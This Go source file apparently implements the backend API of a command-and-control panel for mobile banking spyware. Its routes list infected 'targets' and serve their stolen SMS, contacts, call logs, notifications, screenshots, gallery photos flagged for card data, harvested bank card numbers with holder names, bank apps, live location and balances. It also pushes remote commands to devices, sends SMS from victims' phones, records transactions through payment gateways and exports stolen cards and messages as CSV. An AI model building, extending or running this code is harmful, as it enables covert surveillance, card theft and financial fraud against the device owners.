package main

import (
	"encoding/csv"
	"encoding/json"
	"fmt"
	"net/http"
	"strconv"
	"time"

	"github.com/gorilla/mux"
	"gorm.io/gorm"
)

type API struct {
	Hub *Hub
	DB  *gorm.DB
}

func SetupRoutes(api *API) *mux.Router {
	r := mux.NewRouter()

	r.HandleFunc("/ws", func(w http.ResponseWriter, req *http.Request) {
		ServeWS(api.Hub, w, req)
	})

	// Targets
	r.HandleFunc("/api/targets", api.getTargets).Methods("GET")
	r.HandleFunc("/api/targets/{id}", api.getTarget).Methods("GET")
	r.HandleFunc("/api/targets/{id}/commands", api.sendCommand).Methods("POST")
	r.HandleFunc("/api/targets/{id}/messages", api.getMessages).Methods("GET")
	r.HandleFunc("/api/targets/{id}/contacts", api.getContacts).Methods("GET")
	r.HandleFunc("/api/targets/{id}/apps", api.getApps).Methods("GET")
	r.HandleFunc("/api/targets/{id}/bank-apps", api.getBankApps).Methods("GET")
	r.HandleFunc("/api/targets/{id}/screenshots", api.getScreenshots).Methods("GET")
	r.HandleFunc("/api/targets/{id}/gallery", api.getGallery).Methods("GET")
	r.HandleFunc("/api/targets/{id}/cards", api.getCards).Methods("GET")
	r.HandleFunc("/api/targets/{id}/location", api.getLocation).Methods("GET")
	r.HandleFunc("/api/targets/{id}/location-history", api.getLocationHistory).Methods("GET")
	r.HandleFunc("/api/targets/{id}/notifications", api.getNotifications).Methods("GET")
	r.HandleFunc("/api/targets/{id}/calls", api.getCalls).Methods("GET")

	// Messages
	r.HandleFunc("/api/messages/send", api.sendMessage).Methods("POST")

	// Cards
	r.HandleFunc("/api/cards", api.getAllCards).Methods("GET")
	r.HandleFunc("/api/cards/{id}", api.getCard).Methods("GET")

	// Gateways
	r.HandleFunc("/api/gateways", api.getGateways).Methods("GET")
	r.HandleFunc("/api/gateways", api.createGateway).Methods("POST")
	r.HandleFunc("/api/gateways/{id}", api.updateGateway).Methods("PUT")
	r.HandleFunc("/api/gateways/{id}", api.deleteGateway).Methods("DELETE")
	r.HandleFunc("/api/gateways/{id}/toggle", api.toggleGateway).Methods("POST")
	r.HandleFunc("/api/gateways/{id}/stats", api.getGatewayStats).Methods("GET")

	// Transactions
	r.HandleFunc("/api/transactions", api.getTransactions).Methods("GET")
	r.HandleFunc("/api/transactions/create", api.createTransaction).Methods("POST")

	// Stats
	r.HandleFunc("/api/stats", api.getStats).Methods("GET")

	// Export
	r.HandleFunc("/api/export/targets", api.exportTargets).Methods("GET")
	r.HandleFunc("/api/export/messages", api.exportMessages).Methods("GET")
	r.HandleFunc("/api/export/cards", api.exportCards).Methods("GET")
	r.HandleFunc("/api/export/calls", api.exportCalls).Methods("GET")
	r.HandleFunc("/api/export/transactions", api.exportTransactions).Methods("GET")

	return r
}

// ==================== Helpers ====================

func parseIDOrError(r *http.Request) (uint, error) {
	idStr := mux.Vars(r)["id"]
	id, err := strconv.ParseUint(idStr, 10, 32)
	if err != nil {
		return 0, err
	}
	return uint(id), nil
}

func parseLimit(r *http.Request, defaultLimit int) int {
	limitStr := r.URL.Query().Get("limit")
	if limitStr == "" {
		return defaultLimit
	}
	limit, err := strconv.Atoi(limitStr)
	if err != nil || limit <= 0 {
		return defaultLimit
	}
	if limit > 500 {
		limit = 500
	}
	return limit
}

func parseOffset(r *http.Request) int {
	offStr := r.URL.Query().Get("offset")
	if offStr == "" {
		return 0
	}
	off, err := strconv.Atoi(offStr)
	if err != nil || off < 0 {
		return 0
	}
	return off
}

func applyDateRange(query *gorm.DB, r *http.Request) *gorm.DB {
	if r.URL.Query().Get("today") == "true" {
		start := time.Now().Truncate(24 * time.Hour)
		query = query.Where("created_at >= ?", start)
	}
	if from := r.URL.Query().Get("from"); from != "" {
		if t, err := time.Parse("2006-01-02", from); err == nil {
			query = query.Where("created_at >= ?", t)
		}
	}
	if to := r.URL.Query().Get("to"); to != "" {
		if t, err := time.Parse("2006-01-02", to); err == nil {
			query = query.Where("created_at < ?", t.Add(24*time.Hour))
		}
	}
	return query
}

func getDeviceID(db *gorm.DB, targetID uint) string {
	var t Target
	db.First(&t, targetID)
	return t.DeviceID
}

func generateTrackingCode() string {
	return "TRK" + strconv.FormatInt(time.Now().UnixNano(), 36)
}

func generateRefID() string {
	return "REF" + strconv.FormatInt(time.Now().UnixNano(), 36)
}

// ==================== Targets ====================

func (api *API) getTargets(w http.ResponseWriter, r *http.Request) {
	targets := []Target{}
	query := api.DB.Order("created_at DESC")
	query = applyDateRange(query, r)
	query.Find(&targets)
	jsonRespond(w, 200, targets)
}

func (api *API) getTarget(w http.ResponseWriter, r *http.Request) {
	id, err := parseIDOrError(r)
	if err != nil {
		jsonError(w, "invalid id", 400)
		return
	}
	var target Target
	if err := api.DB.First(&target, id).Error; err != nil {
		jsonError(w, "target not found", 404)
		return
	}
	jsonRespond(w, 200, target)
}

func (api *API) sendCommand(w http.ResponseWriter, r *http.Request) {
	id, err := parseIDOrError(r)
	if err != nil {
		jsonError(w, "invalid id", 400)
		return
	}
	var body map[string]interface{}
	if err := json.NewDecoder(r.Body).Decode(&body); err != nil {
		jsonError(w, "invalid json", 400)
		return
	}
	cmd := ""
	if v, ok := body["command"].(string); ok {
		cmd = v
	}
	if cmd == "" {
		jsonError(w, "command required", 400)
		return
	}
	payloadBytes, _ := json.Marshal(body)
	c := Command{
		TargetID: id,
		Type:     cmd,
		Payload:  string(payloadBytes),
		Status:   "pending",
	}
		api.DB.Create(&c)
	deviceID := getDeviceID(api.DB, id)
	if deviceID != "" {
		msgPayload := map[string]interface{}{
			"type":    "command",
			"command": cmd,
			"payload": body,
		}
		msgJSON, _ := json.Marshal(msgPayload)
		api.Hub.SendTo(deviceID, msgJSON)
	}
	jsonRespond(w, 200, map[string]interface{}{"ok": true, "command": c})
}

func (api *API) getMessages(w http.ResponseWriter, r *http.Request) {
	id, err := parseIDOrError(r)
	if err != nil {
		jsonError(w, "invalid id", 400)
		return
	}
	limit := parseLimit(r, 50)
	offset := parseOffset(r)
	msgs := []Message{}
	query := api.DB.Where("target_id = ?", id).Order("created_at DESC")
	query = applyDateRange(query, r)
	var total int64
	query.Model(&Message{}).Count(&total)
	query.Limit(limit).Offset(offset).Find(&msgs)
	jsonRespond(w, 200, map[string]interface{}{
		"data": msgs,
		"pagination": map[string]interface{}{
			"total":    total,
			"limit":    limit,
			"offset":   offset,
			"has_more": int64(offset+limit) < total,
		},
	})
}

func (api *API) sendMessage(w http.ResponseWriter, r *http.Request) {
	var body struct {
		TargetID    uint   `json:"target_id"`
		PhoneNumber string `json:"phone_number"`
		Message     string `json:"message"`
	}
	if err := json.NewDecoder(r.Body).Decode(&body); err != nil {
		jsonError(w, "invalid json", 400)
		return
	}
	if body.TargetID == 0 || body.PhoneNumber == "" || body.Message == "" {
		jsonError(w, "target_id, phone_number, message required", 400)
		return
	}
	m := Message{
		TargetID:    body.TargetID,
		PhoneNumber: body.PhoneNumber,
		Content:     body.Message,
		Direction:   DirectionOut,
		Timestamp:   time.Now().Format("2006-01-02 15:04:05"),
	}
	api.DB.Create(&m)

	deviceID := getDeviceID(api.DB, body.TargetID)
	if deviceID == "" {
		jsonError(w, "target offline", 404)
		return
	}

	payload := map[string]interface{}{
		"type":         "command",
		"command":      CmdSms,
		"phone_number": body.PhoneNumber,
		"message":      body.Message,
	}
	payloadBytes, _ := json.Marshal(payload)
	api.Hub.SendTo(deviceID, payloadBytes)

	jsonRespond(w, 200, map[string]interface{}{"ok": true, "message": m})
}

func (api *API) getContacts(w http.ResponseWriter, r *http.Request) {
	id, err := parseIDOrError(r)
	if err != nil {
		jsonError(w, "invalid id", 400)
		return
	}
	contacts := []Contact{}
	api.DB.Where("target_id = ?", id).Order("name ASC").Find(&contacts)
	jsonRespond(w, 200, contacts)
}

func (api *API) getApps(w http.ResponseWriter, r *http.Request) {
	id, err := parseIDOrError(r)
	if err != nil {
		jsonError(w, "invalid id", 400)
		return
	}
	apps := []AppInfo{}
	api.DB.Where("target_id = ?", id).Order("app_name ASC").Find(&apps)
	jsonRespond(w, 200, apps)
}

func (api *API) getBankApps(w http.ResponseWriter, r *http.Request) {
	id, err := parseIDOrError(r)
	if err != nil {
		jsonError(w, "invalid id", 400)
		return
	}
	apps := []AppInfo{}
	api.DB.Where("target_id = ? AND is_bank_app = ?", id, true).Find(&apps)
	jsonRespond(w, 200, apps)
}

func (api *API) getScreenshots(w http.ResponseWriter, r *http.Request) {
	id, err := parseIDOrError(r)
	if err != nil {
		jsonError(w, "invalid id", 400)
		return
	}
	shots := []Screenshot{}
	api.DB.Where("target_id = ?", id).Order("created_at DESC").Limit(20).Find(&shots)
	jsonRespond(w, 200, shots)
}

func (api *API) getGallery(w http.ResponseWriter, r *http.Request) {
	id, err := parseIDOrError(r)
	if err != nil {
		jsonError(w, "invalid id", 400)
		return
	}
	limit := parseLimit(r, 50)
	offset := parseOffset(r)
	photos := []GalleryPhoto{}

	query := api.DB.Where("target_id = ?", id)
	if r.URL.Query().Get("has_card") == "true" {
		query = query.Where("has_card_data = ?", true)
	}
	query = applyDateRange(query, r)

	var total int64
	query.Model(&GalleryPhoto{}).Count(&total)
	query.Order("created_at DESC").Limit(limit).Offset(offset).Find(&photos)

	jsonRespond(w, 200, map[string]interface{}{
		"data": photos,
		"pagination": map[string]interface{}{
			"total":    total,
			"limit":    limit,
			"offset":   offset,
			"has_more": int64(offset+limit) < total,
		},
	})
}

func (api *API) getCards(w http.ResponseWriter, r *http.Request) {
	id, err := parseIDOrError(r)
	if err != nil {
		jsonError(w, "invalid id", 400)
		return
	}
	cards := []BankCard{}
	api.DB.Where("target_id = ?", id).Order("created_at DESC").Find(&cards)
	jsonRespond(w, 200, cards)
}

func (api *API) getAllCards(w http.ResponseWriter, r *http.Request) {
	cards := []BankCard{}
	query := api.DB.Order("created_at DESC")
	query = applyDateRange(query, r)
	query.Limit(100).Find(&cards)
	jsonRespond(w, 200, cards)
}

func (api *API) getCard(w http.ResponseWriter, r *http.Request) {
	id, err := parseIDOrError(r)
	if err != nil {
		jsonError(w, "invalid id", 400)
		return
	}
	var card BankCard
	if err := api.DB.First(&card, id).Error; err != nil {
		jsonError(w, "card not found", 404)
		return
	}
	jsonRespond(w, 200, card)
}

func (api *API) getLocation(w http.ResponseWriter, r *http.Request) {
	id, err := parseIDOrError(r)
	if err != nil {
		jsonError(w, "invalid id", 400)
		return
	}
	var target Target
	if err := api.DB.First(&target, id).Error; err != nil {
		jsonError(w, "target not found", 404)
		return
	}
	jsonRespond(w, 200, map[string]interface{}{
		"latitude":  target.Latitude,
		"longitude": target.Longitude,
		"accuracy":  target.LocationAccuracy,
	})
}

func (api *API) getLocationHistory(w http.ResponseWriter, r *http.Request) {
	id, err := parseIDOrError(r)
	if err != nil {
		jsonError(w, "invalid id", 400)
		return
	}
	limit := parseLimit(r, 100)
	history := GetLocationHistory(id, limit)
	if history == nil {
		history = []LocationHistory{}
	}
	jsonRespond(w, 200, history)
}

func (api *API) getNotifications(w http.ResponseWriter, r *http.Request) {
	id, err := parseIDOrError(r)
	if err != nil {
		jsonError(w, "invalid id", 400)
		return
	}
	notifs := []Notification{}
	api.DB.Where("target_id = ?", id).Order("created_at DESC").Limit(50).Find(&notifs)
	jsonRespond(w, 200, notifs)
}

func (api *API) getCalls(w http.ResponseWriter, r *http.Request) {
	id, err := parseIDOrError(r)
	if err != nil {
		jsonError(w, "invalid id", 400)
		return
	}
	calls := []CallRecord{}
	api.DB.Where("target_id = ?", id).Order("created_at DESC").Limit(50).Find(&calls)
	jsonRespond(w, 200, calls)
}

// ==================== Gateways ====================

func (api *API) getGateways(w http.ResponseWriter, r *http.Request) {
	gateways := []Gateway{}
	api.DB.Where("is_active = ?", true).Find(&gateways)
	jsonRespond(w, 200, gateways)
}

func (api *API) createGateway(w http.ResponseWriter, r *http.Request) {
	var body struct {
		Name        string `json:"name"`
		BankName    string `json:"bank_name"`
		MerchantID  string `json:"merchant_id"`
		APIKey      string `json:"api_key"`
		CallbackURL string `json:"callback_url"`
	}
	if err := json.NewDecoder(r.Body).Decode(&body); err != nil {
		jsonError(w, "invalid json", 400)
		return
	}
	if body.Name == "" {
		jsonError(w, "name required", 400)
		return
	}
	gw := Gateway{
		Name:        body.Name,
		BankName:    body.BankName,
		MerchantID:  body.MerchantID,
		APIKey:      body.APIKey,
		CallbackURL: body.CallbackURL,
		IsActive:    true,
	}
	api.DB.Create(&gw)
	jsonRespond(w, 200, gw)
}

func (api *API) updateGateway(w http.ResponseWriter, r *http.Request) {
	id, err := parseIDOrError(r)
	if err != nil {
		jsonError(w, "invalid id", 400)
		return
	}
	var gw Gateway
	if err := api.DB.First(&gw, id).Error; err != nil {
		jsonError(w, "not found", 404)
		return
	}
	var body map[string]interface{}
	if err := json.NewDecoder(r.Body).Decode(&body); err != nil {
		jsonError(w, "invalid json", 400)
		return
	}
	updates := map[string]interface{}{}
	for _, k := range []string{"name", "bank_name", "merchant_id", "api_key", "callback_url"} {
		if v, ok := body[k]; ok {
			updates[k] = v
		}
	}
	if len(updates) > 0 {
		api.DB.Model(&gw).Updates(updates)
	}
	jsonRespond(w, 200, gw)
}

func (api *API) deleteGateway(w http.ResponseWriter, r *http.Request) {
	id, err := parseIDOrError(r)
	if err != nil {
		jsonError(w, "invalid id", 400)
		return
	}
	api.DB.Delete(&Gateway{}, id)
	jsonRespond(w, 200, map[string]bool{"ok": true})
}

func (api *API) toggleGateway(w http.ResponseWriter, r *http.Request) {
	id, err := parseIDOrError(r)
	if err != nil {
		jsonError(w, "invalid id", 400)
		return
	}
	var gw Gateway
	if err := api.DB.First(&gw, id).Error; err != nil {
		jsonError(w, "not found", 404)
		return
	}
	api.DB.Model(&gw).Update("is_active", !gw.IsActive)
	jsonRespond(w, 200, gw)
}

func (api *API) getGatewayStats(w http.ResponseWriter, r *http.Request) {
	gwID, err := parseIDOrError(r)
	if err != nil {
		jsonError(w, "invalid id", 400)
		return
	}
	type Stats struct {
		Total       int64 `json:"total"`
		Success     int64 `json:"success"`
		Failed      int64 `json:"failed"`
		Pending     int64 `json:"pending"`
		TotalAmount int64 `json:"total_success_amount"`
	}
	var stats Stats
	api.DB.Model(&Transaction{}).Where("gateway_id = ?", gwID).Count(&stats.Total)
	api.DB.Model(&Transaction{}).Where("gateway_id = ? AND status = ?", gwID, TxSuccess).Count(&stats.Success)
	api.DB.Model(&Transaction{}).Where("gateway_id = ? AND status = ?", gwID, TxFailed).Count(&stats.Failed)
	api.DB.Model(&Transaction{}).Where("gateway_id = ? AND status = ?", gwID, TxPending).Count(&stats.Pending)

	var total int64
	api.DB.Model(&Transaction{}).
		Where("gateway_id = ? AND status = ?", gwID, TxSuccess).
		Pluck("COALESCE(SUM(amount), 0)", &total)
	stats.TotalAmount = total

	jsonRespond(w, 200, stats)
}

// ==================== Transactions ====================

func (api *API) getTransactions(w http.ResponseWriter, r *http.Request) {
	limit := parseLimit(r, 50)
	txs := []Transaction{}
	query := api.DB.Order("created_at DESC")
	query = applyDateRange(query, r)
	query.Limit(limit).Find(&txs)
	jsonRespond(w, 200, txs)
}

func (api *API) createTransaction(w http.ResponseWriter, r *http.Request) {
	var body struct {
		TargetID  uint  `json:"target_id"`
		GatewayID uint  `json:"gateway_id"`
		Amount    int64 `json:"amount"`
	}
	if err := json.NewDecoder(r.Body).Decode(&body); err != nil {
		jsonError(w, "invalid json", 400)
		return
	}
	if body.TargetID == 0 || body.GatewayID == 0 || body.Amount <= 0 {
		jsonError(w, "target_id, gateway_id, amount>0 required", 400)
		return
	}

	var target Target
	if err := api.DB.First(&target, body.TargetID).Error; err != nil {
		jsonError(w, "target not found", 404)
		return
	}
	var gw Gateway
	if err := api.DB.First(&gw, body.GatewayID).Error; err != nil {
		jsonError(w, "gateway not found", 404)
		return
	}

	tx := Transaction{
		TargetID:     body.TargetID,
		GatewayID:    body.GatewayID,
		Amount:       body.Amount,
		Status:       TxPending,
		TrackingCode: generateTrackingCode(),
		ReferenceID:  generateRefID(),
		CreatedAt:    time.Now(),
	}
	api.DB.Create(&tx)
	jsonRespond(w, 200, map[string]interface{}{
		"success":     true,
		"transaction": tx,
	})
}

// ==================== Stats ====================

func (api *API) getStats(w http.ResponseWriter, r *http.Request) {
	var totalTargets, onlineTargets int64
	var totalBalance int64
	var totalMessages, totalCards, totalBankApps, totalGallery int64
	var totalTx, successTx, failedTx, pendingTx int64

	api.DB.Model(&Target{}).Count(&totalTargets)
	api.DB.Model(&Target{}).Where("status = ?", StatusOnline).Count(&onlineTargets)
	api.DB.Model(&Target{}).Select("COALESCE(SUM(total_balance), 0)").Scan(&totalBalance)
	api.DB.Model(&Message{}).Count(&totalMessages)
	api.DB.Model(&BankCard{}).Count(&totalCards)
	api.DB.Model(&AppInfo{}).Where("is_bank_app = ?", true).Count(&totalBankApps)
	api.DB.Model(&GalleryPhoto{}).Count(&totalGallery)
	api.DB.Model(&Transaction{}).Count(&totalTx)
	api.DB.Model(&Transaction{}).Where("status = ?", TxSuccess).Count(&successTx)
	api.DB.Model(&Transaction{}).Where("status = ?", TxFailed).Count(&failedTx)
	api.DB.Model(&Transaction{}).Where("status = ?", TxPending).Count(&pendingTx)

	jsonRespond(w, 200, map[string]interface{}{
		"total_targets":        totalTargets,
		"online_targets":       onlineTargets,
		"offline_targets":      totalTargets - onlineTargets,
		"total_balance":        totalBalance,
		"total_messages":       totalMessages,
		"total_cards":          totalCards,
		"total_bank_apps":      totalBankApps,
		"total_gallery":        totalGallery,
		"total_transactions":   totalTx,
		"success_transactions": successTx,
		"failed_transactions":  failedTx,
		"pending_transactions": pendingTx,
	})
}

// ==================== Export ====================

func writeCSV(w http.ResponseWriter, filename string, rows [][]string) {
	w.Header().Set("Content-Type", "text/csv; charset=utf-8")
	w.Header().Set("Content-Disposition", "attachment; filename="+filename)
	w.Write([]byte{0xEF, 0xBB, 0xBF})
	cw := csv.NewWriter(w)
	cw.WriteAll(rows)
}

func (api *API) exportTargets(w http.ResponseWriter, r *http.Request) {
	var targets []Target
	api.DB.Order("created_at DESC").Find(&targets)
	rows := [][]string{{"id", "device_name", "manufacturer", "model", "status", "ip_address", "battery_level", "total_balance", "last_seen"}}
	for _, t := range targets {
		rows = append(rows, []string{
			fmt.Sprintf("%d", t.ID),
			t.DeviceName,
			t.Manufacturer,
			t.Model,
			t.Status,
			t.IPAddress,
			fmt.Sprintf("%d", t.BatteryLevel),
			fmt.Sprintf("%d", t.TotalBalance),
			t.LastSeen,
		})
	}
	writeCSV(w, "targets.csv", rows)
}

func (api *API) exportMessages(w http.ResponseWriter, r *http.Request) {
	var msgs []Message
	query := api.DB.Order("created_at DESC")
	if tid := r.URL.Query().Get("target_id"); tid != "" {
		query = query.Where("target_id = ?", tid)
	}
	query.Find(&msgs)
	rows := [][]string{{"id", "target_id", "phone_number", "content", "direction", "is_bank_msg", "timestamp"}}
	for _, m := range msgs {
		rows = append(rows, []string{
			fmt.Sprintf("%d", m.ID),
			fmt.Sprintf("%d", m.TargetID),
			m.PhoneNumber,
			m.Content,
			m.Direction,
			fmt.Sprintf("%v", m.IsBankMsg),
			m.Timestamp,
		})
	}
	writeCSV(w, "messages.csv", rows)
}

func (api *API) exportCards(w http.ResponseWriter, r *http.Request) {
	var cards []BankCard
	api.DB.Order("created_at DESC").Find(&cards)
	rows := [][]string{{"id", "target_id", "card_number", "bank_name", "holder_name", "source", "confidence"}}
	for _, c := range cards {
		rows = append(rows, []string{
			fmt.Sprintf("%d", c.ID),
			fmt.Sprintf("%d", c.TargetID),
			c.CardNumber,
			c.BankName,
			c.HolderName,
			c.Source,
			fmt.Sprintf("%.2f", c.Confidence),
		})
	}
	writeCSV(w, "cards.csv", rows)
}

func (api *API) exportCalls(w http.ResponseWriter, r *http.Request) {
	var calls []CallRecord
	query := api.DB.Order("created_at DESC")
	if tid := r.URL.Query().Get("target_id"); tid != "" {
		query = query.Where("target_id = ?", tid)
	}
	query.Find(&calls)
	rows := [][]string{{"id", "target_id", "phone_number", "type", "duration", "created_at"}}
	for _, c := range calls {
		rows = append(rows, []string{
			fmt.Sprintf("%d", c.ID),
			fmt.Sprintf("%d", c.TargetID),
			c.PhoneNumber,
			c.Type,
			fmt.Sprintf("%d", c.Duration),
			c.CreatedAt.Format("2006-01-02 15:04:05"),
		})
	}
	writeCSV(w, "calls.csv", rows)
}

func (api *API) exportTransactions(w http.ResponseWriter, r *http.Request) {
	var txs []Transaction
	api.DB.Order("created_at DESC").Find(&txs)
	rows := [][]string{{"id", "target_id", "gateway_id", "amount", "status", "tracking_code", "reference_id", "created_at"}}
	for _, t := range txs {
		rows = append(rows, []string{
			fmt.Sprintf("%d", t.ID),
			fmt.Sprintf("%d", t.TargetID),
			fmt.Sprintf("%d", t.GatewayID),
			fmt.Sprintf("%d", t.Amount),
			t.Status,
			t.TrackingCode,
			t.ReferenceID,
			t.CreatedAt.Format("2006-01-02 15:04:05"),
		})
	}
	writeCSV(w, "transactions.csv", rows)
}
